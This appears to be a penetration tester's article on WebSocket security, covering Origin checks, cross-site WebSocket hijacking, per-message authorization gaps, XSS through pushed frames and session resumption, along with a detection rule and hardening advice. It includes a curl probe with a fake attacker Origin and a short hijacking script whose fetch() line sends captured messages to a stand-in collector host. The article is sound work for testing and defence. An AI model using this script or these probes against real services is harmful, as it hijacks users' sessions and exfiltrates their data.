# WebSocket security: the handshake is the last moment the HTTP security model exists

Authenticate once at the handshake, then trust every frame that crosses the connection until someone closes it: that is the architectural bet every WebSocket application I have tested makes. My thesis after years of testing chat backends, trading dashboards, and notification plumbing is that the socket is a second application hiding behind the first, and it almost never inherits the first application's defenses -- no CORS enforcement on the upgrade, no SameSite protection, no per-request authorization middleware, no body parser any security team has ever tuned. The upgrade request itself is plain HTTP (`GET`, `Upgrade: websocket`, `Sec-WebSocket-Key`, `Connection: Upgrade`, answered by `101 Switching Protocols` with a `Sec-WebSocket-Accept` hash), which means session cookies ride along automatically and the entire security of the connection reduces to whatever Origin check the server performs on that single request. Everything after the 101 is a different world, and testing that world is the job here. I budget the socket engagement with the frame vocabulary: every socket application has a small set of message types -- subscribe, publish, command, ack -- each carrying identifiers and flags. Enumerating that vocabulary (capture an hour of real client traffic, list every `op` value and every field) is one to two hours of work, and it is the map for everything after: object-level gaps hide in identifier fields, privilege abuse hides in flag fields, and the injection surface hides in fields that render. Operators who skip the vocabulary end up fuzzing frames blind; the vocabulary turns socket testing from guesswork into IDOR discipline applied to a new wire format.

## The handshake is a trust decision nobody reviews

The test is cheap and decisive: replay the handshake from a script with an attacker Origin and see whether the server completes the 101.

```
# does the upgrade check Origin at all? one request answers it
curl -s -i --http1.1 -H "Connection: Upgrade" -H "Upgrade: websocket" \
     -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
     -H "Origin: https://evil.attacker.tld" https://target/rt | head -5
# HTTP/1.1 101 Switching Protocols  => no origin enforcement, CSWSH live
```

In my experience roughly half the endpoints I have tested either skip the check entirely or implement it as a substring comparison, so `evil.target.com.attacker.io` sails through. Token transport is the second finding on almost every engagement: a JWT in the query string of the upgrade URL (`wss://target/socket?token=eyJ...`) leaks into proxy logs, access logs, and the Referer header of any page that links to it, and WebSocket tokens are frequently longer-lived than the session cookie they sit beside. Third, check whether a cleartext `ws://` listener exists behind the `wss://` interface -- browsers block mixed content so nobody notices from the frontend, but any non-browser client on the network path can still connect. When socket.io is in the stack, test the connection-string handshake itself: its transport negotiation and its CORS option are configured separately from the app's CORS, and the socket-level setting is the one people forget. The result: teams harden the HTTP perimeter for years while the socket was accepted from any origin the whole time, because the socket's security review never happened.

## The operator decision path

The first fork is the moment the 101 answers with an attacker Origin. The tempting option is to deploy the CSWSH page against a victim test account immediately -- the exploit is one script tag, it is right there. Wrong turn, and the reason is evidence sequencing: a working hijack against your own account proves the mechanism, but the report still needs the second half -- what the channel carries that matters. If the socket only pushes notification counts, the finding is Medium despite the beautiful PoC; if it carries order updates or tokens, it is Critical, and the payload hunting takes another hour regardless of when the PoC was built. The right move is characterizing the channel's payload value first, because the PoC page is the same artifact either way.

The second fork comes at the per-message authorization test. You substitute the channel ID and a foreign channel's frames arrive. The tempting option is to harvest aggressively -- subscribe to every ID in range, dump the bus, prove scale. Wrong turn on production: mass-subscribing to a real message bus is a read amplification event the backend's own metrics will show, and on a trading or support system it can trip data-loss-prevention tooling mid-engagement. The right move is two subscriptions: your own (baseline) and one adjacent ID (proof), captured with timestamps, then a range estimate for the report without the harvest. The pattern evidence prices the finding; the harvest only adds risk.

## Cross-site WebSocket hijacking: CSRF with a longer memory

CSWSH is the socket equivalent of classic CSRF, and the proof of concept is a single attacker page that opens a WebSocket to the target from the victim's browser:```
<script>
  const ws = new WebSocket("wss://target/rt");  // victim's cookies ride along
  ws.onopen = () => ws.send(JSON.stringify({op:"sub", ch:4812}));
  ws.onmessage = (m) => fetch("https://attacker.tld/collect", {method:"POST", body:m.data});
</script>
```

The cookies travel, the Origin check is absent, and now the attacker has something CSRF never gave them: a bidirectional, persistent channel. CSRF lets you fire one state-changing request; CSWSH lets you hold a conversation with the backend as the victim, reading every pushed message and sending arbitrary ones for the life of the connection. That asymmetry upgrades the class from forged action to live impersonation, and it is why I rate a missing Origin check on an authenticated socket as High even when the HTTP surface around it is clean. SameSite=Lax blunts the browser-driven case for cross-site POSTs, but WebSocket upgrades are GET requests initiated by client-side script, and the header-level defense -- a strict, anchored origin allowlist -- is not something SameSite delivers for you. The exploit page above is the entire report for this class.

## Per-message authorization is where the money leaks

The most valuable finding in this whole space is not the handshake; it is the message-level authorization gap inside an authenticated connection. Applications validate the user at upgrade and then process message payloads as if the connection itself were an authorization proof. The classic case: a chat or trading socket where the client sends a channel or room identifier in each frame, and the server routes the subscription without checking that the user owns that channel -- change the ID from 4812 to 4813 and you receive someone else's messages, live. I have found the same pattern in trading platforms where the frame contained an account identifier, and in support tooling where the frame contained a ticket ID -- in every case the HTTP API enforced object-level access correctly, and the socket skipped it. Object-level authorization failures hide here because the socket bypasses every middleware and request-scoped guard the HTTP layer uses; a team can run ASVS honestly at the HTTP layer and still ship a socket that exposes their entire message bus.

```
# per-message authorization: substitute the channel ID inside the frame
# baseline (own channel):        {"op":"sub","ch":4812}
# substituted (foreign channel): {"op":"sub","ch":4813}
# if 4813's messages arrive on your authenticated connection, the socket
# treats the upgrade as the authorization and skips object-level checks
```

## Server-pushed frames and the trust the client gets

Test in both directions. The frames the server pushes are frequently assembled from user-controlled material -- other users' display names, room topics, injected event data -- and they land in DOM sinks on every connected client. That is stored XSS with a delivery mechanism no WAF inspects, because the payload transits a socket the WAF never parses, and it detonates not where it was submitted but wherever the message renders. I have used a poisoned room topic to get script execution on every member who joined after me. Beyond injection, look at what the server trusts in inbound frames: command routing, privilege flags, role fields inside the JSON, action names that map to internal functions. Fat-message anti-patterns -- the client sending `is_admin` or `actorId` inside the frame -- are endemic in socket code, because developers design the message schema as if the client were another trusted backend service. The attacker economics favor the socket heavily: no WAF, no rate limit in most deployments, a persistent connection that defeats request-scoped throttling, and a protocol many SIEMs do not reconstruct.

## Opsec and cost accounting

Socket testing's noise ledger is different from HTTP's in one decisive way: the connection is stateful, so your activity is one long-lived session from the server's perspective, and the aggregate behavior -- not the request count -- is what monitoring sees. The handshake probes are cheap (one request each, indistinguishable from normal client connects). The costs concentrate in frame volume: a fuzzing pass that sends 5,000 frames writes 5,000 message-log entries from one connection, and per-connection metrics (message rate, subscription count) are exactly the telemetry socket backends do collect -- a single connection holding 200 simultaneous subscriptions is an anomaly any dashboard flags. My accounting rules: one connection at a time, subscription counts in the low double digits, frame rates paced to human rhythms, and the race or flood tests only against staging. The loudest single step in the class is mass subscription on a production bus -- read amplification the backend feels -- and the quietest is the handshake Origin probe. One more cost operators forget: long-lived test connections hold server resources, so a debugging session that leaves ten idle sockets open for hours is a small denial-of-service against the connection pool. Close what you open; the client's ops dashboard remembers your sessions.## Failure modes and how they lie to you

The first failure is the 101 that is not really open. Your attacker-Origin handshake gets 101, you declare CSWSH live, and the PoC page receives an immediate close frame -- the server completed the upgrade and then an application-level middleware validated the session or Origin on the first frame and dropped you. How you notice: the connection's lifetime is under a second and the close code (1008, policy violation) names the reason. Wrong recovery is reporting the handshake gap. Right recovery is reading the close code and re-testing with a valid session plus the attacker Origin -- which is the actual CSWSH condition anyway; the origin check may live at the frame layer where it still protects (or still fails) the real users.

The second failure is the silent subscription. You substitute the channel ID, no frames arrive, and the tempting conclusion is "authorization enforced." Wrong turn, because many backends acknowledge subscriptions asynchronously or only push on activity -- the foreign channel may simply have been quiet during your test window. How you notice: your own baseline channel was also quiet, which means the test proved nothing about either. Wrong recovery is concluding safety. Right recovery is generating activity on the foreign channel (from a second test account you control) and watching for the frame -- a controlled cross-tenant message is the only decisive evidence, and it needs the two-account setup you should have built before touching the socket.

The third failure is the proxy that breaks the test. Through Burp, frames are visible and the substitution works; from a raw script, the connection fails or behaves differently -- because the proxy negotiates HTTP/1.1 while the production path uses HTTP/2-to-1.1 WebSocket-over-HTTP/2 (RFC 8441 extended CONNECT), or the proxy rewrites headers the server validates. How you notice: the same frame succeeds in one path and fails in another. Wrong recovery is trusting whichever path produced the finding. Right recovery is characterizing which path real clients use (check the browser's actual negotiated protocol in devtools) and running the decisive tests on that path, because the attacker's exploit runs on the victim's path, not yours.

## Reconnection, resumption, and the state that lingers

The lifecycle after the first drop is its own attack surface and almost nobody tests it. Clients reconnect automatically, and the question is what the server honors during resumption: does a resumed connection re-run the upgrade authentication, or does a session/resume token (socket.io's reconnection state, custom `resume` frames) carry the prior identity without revalidation? Capture the resumption exchange with a proxy, then replay the resume frame after the victim's session has been terminated -- if the socket revives, logout does not cover the socket, which is the session-invalidation class recurring one protocol up. The same replay logic applies to queued messages: a resumption that drains a queue built during the victim's absence delivers content the attacker subscribed to earlier. The connection's identity has a lifetime of its own, and any mechanism that extends that lifetime (resume tokens, queued delivery, sticky sessions at the proxy) is a session boundary you must test like one.

## Where defenders get it wrong, and what remains observable

The common defensive instinct -- validate at upgrade, deploy behind the same proxy as HTTP, done -- fails because each layer behaves differently at the socket. Reverse proxies must forward `Upgrade` and `Connection` headers and hold long-lived connections; misconfigured idle timeouts silently drop sockets, which trains developers to add client-side reconnect storms no rate limiter understands. Monitoring is worse: most network tooling either terminates WebSocket upgrades badly or records only the handshake, so the bulk of the application's traffic is a blind spot with a single log line. What remains observable when the attack succeeds:| Signal | Telemetry | Meaning | Noise |
|---|---|---|---|
| Upgrade with foreign Origin | proxy/ingress log, `Origin` on 101 | CSWSH probing | low |
| 101 from non-browser client | UA + header entropy on upgrade | scripted socket access | low |
| Frame-ID substitution pattern | app message log, sub enum | object-level gap in use | very low |
| High-rate frames from one connection | per-connection metrics | throttling defeated | medium |
| Token in upgrade query string | access log, `token=` in URI | token leakage | none |

My recommendation to teams is to treat the socket as a separate service with its own review: anchored origin validation, message schema re-authenticated server-side per frame, object-level checks inside every handler, and socket-level rate limiting keyed per connection, not per IP. The blind spot in one story: on a trading-platform engagement the client's SOC could show me every HTTP request the platform made and nothing the socket sent -- the socket carried order placement, and it had carried it unlogged for two years. The finding that pays is not "CSWSH is possible"; it is "your telemetry for this channel is a single handshake line," because that is what let everything else live.

## The dialectic: the strongest socket defense, argued honestly

The strongest WebSocket deployment I have tested: the upgrade accepted only from an anchored origin allowlist, compared with strict equality after normalization; the session validated at upgrade and re-proven in every message handler; token transport in a header rather than the upgrade URL; subscriptions authorized server-side against the object model; per-connection rate limits; and resumption treated as fresh authentication. I have lost arguments against sockets built this way. The bypass evolution runs through the deployment fabric. First, proxy drift: the origin check lives in the application, but the ingress terminates the upgrade, and a misconfigured route or a forgotten `ws://` listener accepts what the application would refuse. Second, the resumption economy: reconnect storms train teams to make resumption cheap, and cheap resumption is where identity replay lives; I have tested sockets whose resume token outlived the session by hours. Third, schema decay: handlers are added faster than authorization is reviewed, and the socket that started with two operations ends the year with nine, three added during an incident by someone who never read the guard code. Where the defense genuinely holds: it converts the socket from a trust anomaly into an ordinary service. What remains unheld is the fabric around it -- every proxy, listener, and resume path is a place where the strongest design quietly does not apply.

## End-to-end trace: one upgrade, from attacker page to harvested frames

One artifact: a single WebSocket handshake from an attacker page in a victim's browser.

1. Lure. The victim loads the attacker page; its script constructs `new WebSocket("wss://target/rt")`. Transition: the attack enters the victim's trust context.
2. Upgrade request. The browser sends GET with `Upgrade: websocket`, `Sec-WebSocket-Key` -- and the session cookie, SameSite notwithstanding, because this is a GET initiated by script. Transition: the victim's identity rides on an attacker-chosen request.
3. Origin decision. The server compares `Origin: https://evil.attacker.tld` against its allowlist -- or, on the deployment class this piece is about, does not compare at all. Transition: the trust decision the whole class lives on is one line of code.
4. Accept. `101 Switching Protocols` with the `Sec-WebSocket-Accept` hash. Transition: HTTP ends; the second application begins.
5. Frame in. The script sends `{"op":"sub","ch":4812}` -- the victim's real channel. Transition: the attacker acts as the victim at the message layer.
6. Frames out. Order updates stream back; the script forwards each to the collector. Transition: a bidirectional impersonation channel is live.
7. Terminal state. The victim closes the tab; the socket dies -- unless a resume mechanism exists, which is the next test.

The transition that defines the class is step 3: one string comparison, made once, governs everything that follows.

## Actor tiers: three budgets, one 101 response

Script kiddie: deploys the CSWSH page against anyone they can phish onto it. Telemetry: one 101 from a foreign origin, then a normal-looking session -- the loud part is social, not protocol.

Organized intrusion set: skips the browser entirely. A token from an infostealer connects a scripted socket, subscribing with production-shaped pacing. The tell is the 101 from a non-browser client, which almost nobody logs.

Advanced / resourced actor: never opens a suspicious connection. They ride the victim's own client: a poisoned room topic pushed to every member, a resume token replayed from a host the victim already uses. What the server says to whom matters more than origin checks at that tier.

## Detection engineering: one rule, honest false positives

```yaml
title: WebSocket upgrade from non-allowlisted origin
id: c81d4a93-27e5-4f0b-9c46-8d3e2a5b7f10
status: stable
logsource:
  category: webserver
  product: ingress
detection:
  selection:
    http.status: 101
    cs_Method: 'GET'
  filter_origins:
    requestOrigin|endswith:
      - '.target-app.com'
  condition: selection and not filter_origins
tags:
  - attack.t1559
```

False-positive budget: native desktop clients that open sockets with no Origin header -- missing-field events, filtered once inventoried. After tuning the rule is near-silent, and I accept it because the 101 line is the only trace most ingress stacks keep of the socket session; the alternative is learning about CSWSH from the victim.

## What I would hunt next

First, WebSocket-over-HTTP/2 (RFC 8441): proxies and test tooling diverge on it, and origin enforcement may differ per transport path. Second, permessage-deflate: shared compression dictionaries raise a CRIME-family question nobody has asked about sockets. Third, the fan-out layer behind the socket -- Redis pub/sub, Kafka topics -- where subscription authorization is actually enforced; poisoning a topic name there bypasses the application entirely. Fourth, the mobile client's socket, kept alive across background transitions, generating resume traffic the web tier never exercises.
**An authenticated WebSocket is not an authenticated user -- it is an unauthenticated user until every frame proves otherwise.**

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
